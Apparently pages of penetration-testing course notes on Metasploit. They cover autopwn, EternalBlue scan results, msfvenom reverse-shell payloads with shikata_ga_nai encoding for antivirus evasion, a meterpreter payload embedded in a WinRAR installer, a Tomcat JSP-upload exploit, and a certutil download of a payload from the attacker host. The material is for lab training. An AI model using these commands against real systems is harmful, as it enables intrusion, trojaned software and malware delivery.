- SMTP uses TCP port 25 by default. It is can also be configured to run on TCP port 465 and 587.
- We can utilize auxiliary modules to enumerate the version of SMTP as well as user accounts on the target system.

---

## PAGE 18

**[1]**

**github.com/hahwul/metasploit-autopwn**

metasploit plugin for easy exploit & vulnerability attack.

But, the db_autopwn command is removed from official distribution.

Install

1. Clone this repo or download "db_autopwn.rb" file
   - clone this repository
     ```text
     #> git clone https://github.com/hahwul/metasploit-autopwn
     ```
   or
   - download db_autopwn.rb file in metasploit plugin directory
     ```text
     wget https://raw.githubusercontent.com/hahwul/metasploit-autopwn/master/db_autopwn.rb
     ```
2. Move db_autopwn.rb file into metasploit plugin directory
   ```text
   #> cd metasploit-autopwn
   #> cp db_autopwn.rb /usr/share/metasploit-framework/plugins
   ```

(Repository sidebar: `db_autopwn.rb` · 3 years ago · No releases published · No packages published · Languages: Ruby 100.0%)

**[2]**

```text
kali@kali:~/Downloads$ ls
db_autopwn.rb
kali@kali:~/Downloads$ sudo mv db_autopwn.rb /usr/share/metasploit-framework/plugins/
```

**[3]**

```text
msf6 > load db_autopwn
[*] Successfully loaded plugin: db_autopwn
msf6 > db_autopwn
```

**[4]**

```text
msf6 > analyze
[*] Analysis for 10.10.10.4
[*] exploit/windows/smb/ms17_010_eternalblue - ready for testing
[*] exploit/windows/smb/ms17_010_psexec - credentials are required
[*] exploit/windows/smb/smb_doublepulsar_rce - ready for testing

msf6 > vulns

Vulnerabilities

Timestamp                 Host        Name
2021-11-14 23:23:13 UTC   10.10.10.4  MS17-010 SMB RCE Detection

References
CVE-2017-0143, CVE-2017-0144, CVE-2017-0145, CVE-2017-0146, CVE-2017-0147, CVE-2017-0148, MSB-MS17-010, URL-https://zerosum0x0.blogspot.com/2017/04/doublepulsar-initial-smb-backdoor-ring.html, URL-https://github.com/countercept/doublepulsar-detection-script, URL-https://technet.microsoft.com/en-us/library/security/ms17-010.aspx, URL-https://github.com/RiskSense-Ops/MS17-010, URL-https://risksense.com/wp-content/uploads/2018/05/White-Paper_Eternal-Blue.pdf, EDB-42030
```

---

## PAGE 19

**[1]**

```text
msf6 > vulns -p 445

Vulnerabilities

Timestamp                 Host        Name
2021-11-15 00:52:13 UTC   10.10.10.4  MS17-010: Security Update for Microsoft Windows SMB Server (4013389) (ETERNALBLUE) (ETERNALCHAMPION) (ETERNALROMANCE) (ETERNALSYNERGY) (WannaCry) (EternalRocks) (Petya) (uncredentialed check)
2021-11-15 00:52:13 UTC   10.10.10.4  SMB Signing not required

References
CVE-2017-0143, CVE-2017-0144, CVE-2017-0145, CVE-2017-0146, CVE-2017-0147, CVE-2017-0148, BID-96703, BID-96704, BID-96705, BID-96706, BID-96707, BID-96709, EDB-ID-41891, EDB-ID-41987, MSFT-MS17-010, IAVA-2017-A-0065, MSKB-4012212, MSKB-4012213, MSKB-4012214, MSKB-4012215, MSKB-4012216, MSKB-4012217, MSKB-4012606, MSKB-4013198, MSKB-4013429, MSKB-4012598, MSF-MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption, NSS-97833, NSS-57608
```

**[2]**

### Client-side Attacks

- A client-side attack is an attack vector that involves coercing a client to execute a malicious payload on their system that consequently connects back to the attacker when executed.
- Client-side attacks typically utilize various social engineering techniques like generating malicious documents or portable executables (PEs).
- Client-side attacks take advantage of human vulnerabilities as opposed to vulnerabilities in services or software running on the target system.
- Given that this attack vector involves the transfer and storage of a malicious payload on the client's system (disk), attackers need to be cognisant of AV detection.

---

## PAGE 20

**[1]**

### Msfvenom

- Msfvenom is a command line utility that can be used to generate and encode MSF payloads for various operating systems as well as web servers.
- Msfvenom is a combination of two utilities, namely; msfpayload and msfencode.
- We can use Msfvenom to generate a malicious meterpreter payload that can be transferred to a client target system. Once executed, it will connect back to our payload handler and provide us with remote access to the target system.

**[2]**

```text
kali@kali:~$ msfvenom -a x86 -p windows/meterpreter/reverse_tcp LHOST=10.10.10.5 LPORT=1234 -f exe > /home/kali/Desktop/Windows_Payloads/payloadx86.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
No encoder specified, outputting raw payload
Payload size: 354 bytes
Final size of exe file: 73802 bytes

kali@kali:~$ cd Desktop/Windows_Payloads/

kali@kali:~/Desktop/Windows_Payloads$ ls
payloadx86.exe
```

**[3]**

```text
kali@kali:~/Desktop/Windows_Payloads$ msfvenom -a x64 -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.10.5 LPORT=1234 -f exe > /home/kali/Desktop/Windows_Payloads/payloadx64.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
No encoder specified, outputting raw payload
Payload size: 510 bytes
Final size of exe file: 7168 bytes

kali@kali:~/Desktop/Windows_Payloads$ ls
payloadx64.exe
```

**[4]**

```text
kali@kali:~/Desktop/Windows_Payloads$ msfvenom --list formats
```

**[5]**

```text
kali@kali:~/Desktop$ msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.10.10.5 LPORT=1234 -f elf > ~/Desktop/Linux_Payloads/payloadx86
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x86 from the payload
No encoder specified, outputting raw payload
Payload size: 123 bytes
Final size of elf file: 207 bytes
```

**[6]**

```text
msf6 > use multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
payload => windows/meterpreter/reverse_tcp
```

---

## PAGE 21

**[1]**

### Encoding Payloads With Msfvenom

- Given that this attack vector involves the transfer and storage of a malicious payload on the client's system (disk), attackers need to be cognisant of AV detection.
- Most end user AV solutions utilize signature based detection in order to identify malicious files or executables.
- We can evade older signature based AV solutions by encoding our payloads.
- Encoding is the process of modifying the payload shellcode with the objective of modifying the payload signature.

**[2]**

```text
kali@kali:~/Desktop$ msfvenom --list encoders

Framework Encoders [--encoder <value>]

    Name                    Rank       Description
    ----                    ----       -----------
    cmd/brace               low        Bash Brace Expansion Command Encoder
    cmd/echo                good       Echo Command Encoder
    cmd/generic_sh          manual     Generic Shell Variable Substitution Command Encoder
    cmd/ifs                 low        Bourne ${IFS} Substitution Command Encoder
    cmd/perl                normal     Perl Command Encoder
    cmd/powershell_base64   excellent  Powershell Base64 Command Encoder
    cmd/printf_php_mq       manual     printf(1) via PHP magic_quotes Utility Command Encoder
    generic/eicar           manual     The EICAR Encoder
    generic/none            normal     The "none" Encoder
```

**[3]**

```text
kali@kali:~/Desktop$ msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.10.5 LPORT=1234 -e x86/shikata_ga_nai -f exe > ~/Desktop/Windows_Payloads/encodedx86.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x86 from the payload
Found 1 compatible encoders
Attempting to encode payload with 1 iterations of x86/shikata_ga_nai
x86/shikata_ga_nai succeeded with size 381 (iteration=0)
x86/shikata_ga_nai chosen with final size 381
Payload size: 381 bytes
Final size of exe file: 73802 bytes
```

**[4]**

```text
kali@kali:~/Desktop/Windows_Payloads$ msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.10.5 LPORT=1234 -i 10 -e x86/shikata_ga_nai -f exe > ~/Desktop/Windows_Payloads/encodedx86.exe
```

---

## PAGE 22

**[1]**

```text
kali@kali:~$ msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.10.5 LPORT=1234 -e x86/shikata_ga_nai -i 10 -f exe -x ~/Downloads/wrar602.exe > ~/Desktop/Windows_Payloads/winrar.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x86 from the payload
Found 1 compatible encoders
Attempting to encode payload with 10 iterations of x86/shikata_ga_nai
x86/shikata_ga_nai succeeded with size 381 (iteration=0)
x86/shikata_ga_nai succeeded with size 408 (iteration=1)
x86/shikata_ga_nai succeeded with size 435 (iteration=2)
x86/shikata_ga_nai succeeded with size 462 (iteration=3)
x86/shikata_ga_nai succeeded with size 489 (iteration=4)
x86/shikata_ga_nai succeeded with size 516 (iteration=5)
x86/shikata_ga_nai succeeded with size 543 (iteration=6)
x86/shikata_ga_nai succeeded with size 570 (iteration=7)
x86/shikata_ga_nai succeeded with size 597 (iteration=8)
x86/shikata_ga_nai succeeded with size 624 (iteration=9)
x86/shikata_ga_nai chosen with final size 624
Payload size: 624 bytes
Final size of exe file: 3104896 bytes

kali@kali:~$ cd Desktop/Windows_Payloads/
kali@kali:~/Desktop/Windows_Payloads$ ls
encodedx86.exe  payloadx64.exe  payloadx86.exe
```

**[2]**

```text
msf6 exploit(multi/handler) > run

[*] Started reverse TCP handler on 10.10.10.5:1234
[*] Sending stage (175174 bytes) to 10.10.10.7
[*] Meterpreter session 1 opened (10.10.10.5:1234 -> 10.10.10.7:49225) at 2021-11-20 19:24:02 -0500

meterpreter > sysinfo
Computer        : WIN7-PC
OS              : Windows 7 (6.1 Build 7601, Service Pack 1).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 5
Meterpreter     : x86/windows

meterpreter > run post/windows/manage/migrate

[!] SESSION may not be compatible with this module:
[!]  * missing Meterpreter features: stdapi_sys_process_set_term_size
[*] Running module against WIN7-PC
[*] Current server process: winrar.exe (2944)
[*] Spawning notepad.exe process to migrate into
[*] Spoofing PPID 0
[*] Migrating into 1720

[+] Successfully migrated into process 1720

meterpreter > sysinfo
Computer        : WIN7-PC
OS              : Windows 7 (6.1 Build 7601, Service Pack 1).
Architecture    : x64
[screenshot ends here]
```

---

## PAGE 23

**[1]**

### Metasploit Resource Scripts

- Metasploit resource scripts are a great feature of MSF that allow you to automate repetitive tasks and commands.
- They operate similarly to batch scripts, whereby, you can specify a set of Msfconsole commands that you want to execute sequentially.
- You can the load the script with Msfconsole and automate the execution of the commands you specified in the resource script.
- We can use resource scripts to automate various tasks like setting up multi handlers as well as loading and executing payloads.

**[2]**

```text
kali@kali:~/Desktop/Windows_Payloads$ ls
encodedx86.exe  payloadx64.exe  payloadx86.exe  winrar.exe  winrar-new.exe
kali@kali:~/Desktop/Windows_Payloads$ vim handler.rc
kali@kali:~/Desktop/Windows_Payloads$ ls
encodedx86.exe  handler.rc  payloadx64.exe  payloadx86.exe  winrar.exe  winrar-new.exe
kali@kali:~/Desktop/Windows_Payloads$ msfconsole -r handler.rc

[*] Starting the Metasploit Framework console...
```

**[3]**

```text
use multi/handler

set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.10.10.5

set LPORT 1234

run
```

---

## PAGE 24

**[1]**

### Exploiting A Vulnerable HTTP File Server

- An HTTP File Server (HFS) is a web server that is designed for file & document sharing.
- HTTP File Servers typically run on TCP port 80 and utilize the HTTP protocol for underlying communication.
- Rejetto HFS is a popular free and open source HTTP file server that can be setup on both Windows and Linux.
- Rejetto HFS V2.3 is vulnerable to a remote command execution attack.
- MSF has an exploit module that we can utilize to gain access to the target system hosting the HFS.

**[2]**

### Exploiting WinRM

Windows Remote Management (WinRM) is a Windows remote management protocol that can be used to facilitate remote access with Windows systems.

WinRM is typically used in the following ways:

- Remotely access and interact with Windows hosts on a local network.
- Remotely access and execute commands on Windows systems on the internet.
- Manage and configure Windows systems remotely.

WinRM typically uses TCP port 5985 and 5986 (HTTPS).

---

## PAGE 25

**[1]**

### Exploiting WinRM

- WinRM implements access control and security for communication between systems through various forms of authentication.
- We can utilize the MSF to identify WinRM users and their passwords as well as execute commands on the target system.
- We can also utilize a MSF WinRM exploit module to obtain a meterpreter session on the target system.

**[2]**

### Exploiting Apache Tomcat

Apache Tomcat, also known as Tomcat server, is a popular, free and open source Java servlet web server.

- It is used to build and host dynamic websites and web applications based on the Java software platform.
- Apache Tomcat utilizes the HTTP protocol to facilitate the underlying communication between the server and clients.
- Apache Tomcat runs on TCP port 8080 by default.

---

## PAGE 26

**[1]**

### Exploiting Apache Tomcat

- The standard Apache HTTP web server is used to host static and dynamic websites or web applications, typically developed in PHP.
- The Apache Tomcat web server is primarily used to host dynamic websites or web applications developed in Java.
- Apache Tomcat V8.5.19 is vulnerable to a remote code execution vulnerability that could potentially allow an attacker to upload and execute a JSP payload in order to gain remote access to the target server.
- We can utilize a prebuilt MSF exploit module to exploit this vulnerability and consequently gain access to the target server.

**[2]**

```text
http://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-12617
https://bz.apache.org/bugzilla/show_bug.cgi?id=61542

msf5 exploit(multi/http/tomcat_jsp_upload_bypass) > set payload java/jsp_shell_bind_tcp
payload => java/jsp_shell_bind_tcp
msf5 exploit(multi/http/tomcat_jsp_upload_bypass) > show options

Module options (exploit/multi/http/tomcat_jsp_upload_bypass):

   Name       Current Setting  Required  Description
   ----       ---------------  --------  -----------
   Proxies                     no        A proxy chain of format type:host:port[,type:host:port][...]
   RHOSTS     10.2.20.126      yes       The target host(s), range CIDR identifier, or hosts file with syntax 'file:<path>'
   RPORT      8080             yes       The target port (TCP)
   SSL        false            no        Negotiate SSL/TLS for outgoing connections
   TARGETURI  /                yes       The URI path of the Tomcat installation
   VHOST                       no        HTTP server virtual host

Payload options (java/jsp_shell_bind_tcp):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LPORT  4444             yes       The listen port
   RHOST  10.2.20.126      no        The target address
   SHELL                   no        The system shell to use.

Exploit target:

   Id  Name
   --  ----
   0   Automatic
```

---

## PAGE 27

**[1]**

```text
root@attackdefense:~# msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.5.4 LPORT=1234 -f exe > meterpreter.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x86 from the payload
No encoder or badchars specified, outputting raw payload
Payload size: 341 bytes
Final size of exe file: 73802 bytes

root@attackdefense:~# ls
Desktop  meterpreter.exe  thinclient_drives

root@attackdefense:~# sudo python -m SimpleHTTPServer 80
sudo: setrlimit(RLIMIT_CORE): Operation not permitted
Serving HTTP on 0.0.0.0 port 80 ...
```

**[2]**

```text
C:\Program Files\Apache Software Foundation\Tomcat 8.5>certutil -urlcache -f http://10.10.5.4/meterpreter.exe meterpreter.exe
certutil -urlcache -f http://10.10.5.4/meterpreter.exe meterpreter.exe
CertUtil: -URLCache command completed successfully.
```
